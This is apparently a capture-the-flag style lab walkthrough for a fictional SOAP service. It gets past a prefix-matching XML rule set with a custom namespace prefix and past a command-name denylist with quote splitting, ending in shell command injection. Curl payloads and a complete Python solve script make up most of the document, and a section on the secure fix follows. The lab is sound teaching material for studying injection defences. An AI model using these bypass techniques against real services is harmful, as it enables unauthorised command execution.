# Walkthrough — Legacy agent service: a reachability check behind prefix-bound rules

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/SnmpReach` ·
**Worker:** `snmp-agent-01` (Alpine, `/bin/sh` = BusyBox ash)

**Very Hard — the rules this lab meets:** *layered defences* (NexaOps' SOAP rule set on the raw body, which
decodes CDATA sections and character references before it looks, then the SNMP agent's own check: no whitespace,
no command names, 48 characters at most) and *a quirk to identify first* (the rule set finds the elements it
screens by their prefix in the raw text; the service finds them by namespace).

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/SnmpReach?wsdl"
   ```

   - `ListTargets` "lists the devices already polled and their communities";
   - `CheckReach(host, community)` "pings a device once from the SNMP agent and returns the output";
   - the schema is `elementFormDefault="qualified"`, and the documentation shows an example body written with
     the prefix `t:` — `<t:host>db-01.nexaops.internal</t:host><t:community>nexaops-ro</t:community>`;
   - "Requests pass the SOAP rule set before they are processed; a refused request gets a soap:Client fault
     naming the rule."

## 2. Use the service normally

2. A helper for the two operations (the body is passed as the argument, in single quotes, so your shell leaves it
   alone):

   ```bash
   snmp() {   # snmp <operation> <body XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:snmpreach:v1/$1\"" --data-binary @- "$NX/soap/SnmpReach" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:snmpreach:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   reach() {  # reach <host element, written out in full>
     snmp CheckReach "<t:CheckReach>$1<t:community>nexaops-ro</t:community></t:CheckReach>"
   }
   snmp ListTargets '<t:ListTargets/>'
   reach '<t:host>db-01.nexaops.internal</t:host>'
   ```

   `ListTargets` returns four devices (`fw-01`, `db-01`, `mon-01` and `edge-gw-pnq`, all `.nexaops.internal`)
   with their communities `nexaops-ro`, `monitoring` and `branch-ro`. `CheckReach` answers with BusyBox ping's
   output, one line per `item`:

   ```xml
   <host>db-01.nexaops.internal</host><community>nexaops-ro</community><reachable>true</reachable>
   <exitCode>0</exitCode><agent>snmp-agent-01</agent><output>
     <item>PING db-01.nexaops.internal (172.30.94.2): 56 data bytes</item>
     <item>64 bytes from 172.30.94.2: seq=0 ttl=42 time=0.115 ms</item><item></item>
     <item>--- db-01.nexaops.internal ping statistics ---</item>
     <item>1 packets transmitted, 1 packets received, 0% packet loss</item>
     <item>round-trip min/avg/max = 0.115/0.115/0.115 ms</item></output>
   ```

   The output is the command's output: whatever runs on the agent comes back here.

## 3. Map the layers

3. The rule set first. A separator, then the same separator written as XML would let you hide it:

   ```bash
   reach '<t:host>127.0.0.1;id</t:host>'
   reach '<t:host>127.0.0.1&#59;id</t:host>'
   reach '<t:host><![CDATA[127.0.0.1;id]]></t:host>'
   reach '<t:host>127.0.0.1&amp;&amp;id</t:host>'
   ```

   All four get the same `soap:Client` fault:

   ```xml
   <faultstring>The request was blocked by XML threat protection.</faultstring>
   <detail><message>Rule 933-SNMP: shell character ';' in &lt;t:host&gt;. Device names and communities are
   letters, digits, dots and hyphens.</message></detail>
   ```

   (the last one names `'&'`). Unlike lab 27's filter, this one decodes CDATA sections and character references
   before it looks. `|`, `` ` ``, `$`, `<`, `>` and line breaks are refused too, and
   `snmp CheckReach '<t:CheckReach><t:host>127.0.0.1</t:host><t:community>ro;id</t:community></t:CheckReach>'`
   is refused "in `<t:community>`": both elements are screened.

4. Look at the detail again: the rule names the element **as you wrote it**, prefix included — `<t:host>`. Write
   the same request with the other prefix the WSDL itself uses:

   ```bash
   reach '<tns:host xmlns:tns="urn:nexaops:agent:snmpreach:v1">127.0.0.1;id</tns:host>'
   ```

   Refused, "in `<tns:host>`". Now with a prefix of your own, bound to the same namespace:

   ```bash
   reach '<x:host xmlns:x="urn:nexaops:agent:snmpreach:v1">127.0.0.1;id</x:host>'
   ```

   ```xml
   <faultcode>soap:Client</faultcode><faultstring>host may not contain the command name 'id'.</faultstring>
   ```

   No rule number and no "XML threat protection": the rule set let the request through, and this refusal comes
   from the SNMP agent, which received `127.0.0.1;id`. To an XML parser `x:host`, `t:host`, `tns:host` and
   `<host xmlns="urn:nexaops:agent:snmpreach:v1">` are the same element — `{urn:nexaops:agent:snmpreach:v1}host`;
   the prefix is a local alias the sender picks. The rule set matches the text `<t:host>` and `<tns:host>`.

5. The SNMP agent's own check, through the gap:

   ```bash
   reach '<x:host xmlns:x="urn:nexaops:agent:snmpreach:v1">127.0.0.1;whoami</x:host>'   # command name 'whoami'
   reach '<x:host xmlns:x="urn:nexaops:agent:snmpreach:v1">127.0.0.1;$(whoami)</x:host>' # command name 'whoami'
   reach '<x:host xmlns:x="urn:nexaops:agent:snmpreach:v1">a b</x:host>'                 # may not contain whitespace.
   ```

   It refuses whitespace (spaces and tabs) and whole command names, and more than 48 characters. It does not
   refuse separators: it trusts the rule set for those.

## 4. Execute the objective

6. A word that is not `whoami` to a regular expression but is `whoami` to the shell: BusyBox ash removes quotes
   before it runs a word, and an empty pair of quotes in the middle of a word removes to nothing.

   ```bash
   reach "<x:host xmlns:x=\"urn:nexaops:agent:snmpreach:v1\">127.0.0.1;who''ami</x:host>"
   ```

   (double quotes outside this time, so your own shell keeps the two single quotes). The reply:

   ```xml
   <host>127.0.0.1;who''ami</host><community>nexaops-ro</community><reachable>true</reachable>
   <exitCode>0</exitCode><agent>snmp-agent-01</agent><output>
     <item>PING 127.0.0.1 (127.0.0.1): 56 data bytes</item>
     <item>64 bytes from 127.0.0.1: seq=0 ttl=42 time=0.044 ms</item><item></item>
     <item>--- 127.0.0.1 ping statistics ---</item>
     <item>1 packets transmitted, 1 packets received, 0% packet loss</item>
     <item>round-trip min/avg/max = 0.044/0.044/0.044 ms</item>
     <item>svc-agent</item></output>
   ```

   The last line is `whoami`'s output. The default namespace works the same way:
   `<host xmlns="urn:nexaops:agent:snmpreach:v1">127.0.0.1;who''ami</host>` — and so does an unqualified
   `<host>`, because the service reads the parameter by its local name.

## Why it works

Two components read one request two ways. The rule set treats the XML as text and recognises the screened
elements by the prefixes the integration guide uses (`t:`, `tns:`); everything else it never looks inside. The
service parses the XML, and for the parser the prefix is only an alias for the namespace. Behind them, the SNMP
agent keeps a denylist of whitespace and command names — quote removal turns `who''ami` into `whoami` after the
check — and pastes the host into `ping -c 1 -W 1 {host}` for `/bin/sh -c`. The `;` ends the ping command and
BusyBox ash runs the next one.

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `snmp-agent-01` reports a `whoami` execution inside an `snmp.reach` operation in vulnerable
mode. `id` (step 4) runs too, but it is not the objective.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `reach '<t:host>db-01.nexaops.internal</t:host>'` still pings, under any prefix.
3. The rule set refuses `<t:host>127.0.0.1;id</t:host>` exactly as before — it is the same rule set.
4. `127.0.0.1;who''ami` under `x:` now gets a `soap:Client` fault, "host must be a device host name or IP
   address.", and nothing runs.

## Why the fix works

```python
host = require_host(str_param(params, "host"), HOST_MESSAGE)    # an IP address or an RFC 1123 host name
res = ctx.run(["ping", "-c", "1", "-W", "1", "--", host], timeout=10, merge_stderr=True)
```

The SNMP agent validates the value it is about to use, with an allowlist that says what a device name *is*, so no
prefix, encoding or quoting trick matters; and ping gets the host as one argument after `--`, so no shell ever
parses it. A rule set in front of a service can stay as an extra layer, but if it has to understand XML it must
parse it, namespace-aware, exactly as the service does — never match prefixes in the raw text.

## Solution script

`solve.py` (Python 3, standard library only) does every step above: it signs in and copies the key from
My account, lists the targets, shows the `t:` refusal and the SNMP agent's own refusal under another prefix, and
sends `127.0.0.1;who''ami` in an `<x:host>` element. Run it with `python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 50 solution: an SNMP reach check behind prefix-bound rules.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, lists the SNMP targets, shows that the SOAP rule
set refuses a separator in <t:host>, then sends the same host element under a namespace prefix the rule set does
not know. The SNMP agent refuses whole command names, so the command is split with an empty quote pair:
127.0.0.1;who''ami. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')
NS = "urn:nexaops:agent:snmpreach:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSU = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd"
USER = "marcus.chen"


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def soap(base: str, key: str, operation: str, body: str):
    """Call SnmpReach with a WS-Security UsernameToken. Returns (reply element, None) or (None, fault text)."""
    envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}" xmlns:wsu="{WSU}">'
                f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                f'<wsse:Password Type="PasswordText">{key}</wsse:Password></wsse:UsernameToken></wsse:Security>'
                f"</soapenv:Header><soapenv:Body>{body}</soapenv:Body></soapenv:Envelope>")
    request = urllib.request.Request(f"{base}/soap/SnmpReach", data=envelope.encode(), method="POST",
                                     headers={"Content-Type": "text/xml; charset=utf-8",
                                              "SOAPAction": f'"{NS}/{operation}"'})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            data = response.read()
    except urllib.error.HTTPError as exc:
        data = exc.read()
    root = ET.fromstring(data)
    fault = root.find(f".//{{{SOAP11}}}Fault")
    if fault is not None:
        text = fault.findtext("faultstring") or ""
        detail = fault.findtext("detail/message")
        return None, f"{text} {detail}" if detail else text
    return root.find(f".//{{{NS}}}{operation}Response"), None


def check(base: str, key: str, host_element: str):
    return soap(base, key, "CheckReach",
                f"<t:CheckReach>{host_element}<t:community>nexaops-ro</t:community></t:CheckReach>")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, USER)
    print(f"[+] API key of {USER} copied from My account")

    # 1. The targets the SNMP agent polls, and a normal reach check.
    reply, fault = soap(base, key, "ListTargets", "<t:ListTargets/>")
    if fault:
        fail(f"ListTargets refused: {fault}")
    targets = [item.findtext("host") for item in reply.find("targets")]
    print(f"[+] {reply.findtext('agent')} polls {', '.join(targets)}")
    reply, fault = check(base, key, "<t:host>127.0.0.1</t:host>")
    if fault:
        fail(f"a plain reach check was refused: {fault}")
    print(f"[+] CheckReach 127.0.0.1: reachable={reply.findtext('reachable')}")

    # 2. The rule set screens <t:host> (and <tns:host>) for shell characters...
    _, fault = check(base, key, "<t:host>127.0.0.1;id</t:host>")
    print(f"[+] <t:host>127.0.0.1;id</t:host>: {fault}")

    # 3. ...but a prefix is only a name: <x:host> in the same namespace is the same element to the service.
    prefixed = f'<x:host xmlns:x="{NS}">{{}}</x:host>'
    _, fault = check(base, key, prefixed.format("127.0.0.1;whoami"))
    print(f"[+] <x:host>127.0.0.1;whoami</x:host>: {fault or 'accepted'}")

    # 4. The SNMP agent itself refuses whole command names: an empty quote pair splits the word for it, not for ash.
    host = "127.0.0.1;who''ami"
    reply, fault = check(base, key, prefixed.format(escape(host)))
    if fault:
        fail(f"{host} refused: {fault}")
    output = [item.text or "" for item in reply.find("output")]
    user = output[-1].strip() if output else ""
    if not user or " " in user:
        fail(f"no command output: {output}")
    print(f"[+] whoami on {reply.findtext('agent')}: {user}")


if __name__ == "__main__":
    main()
```
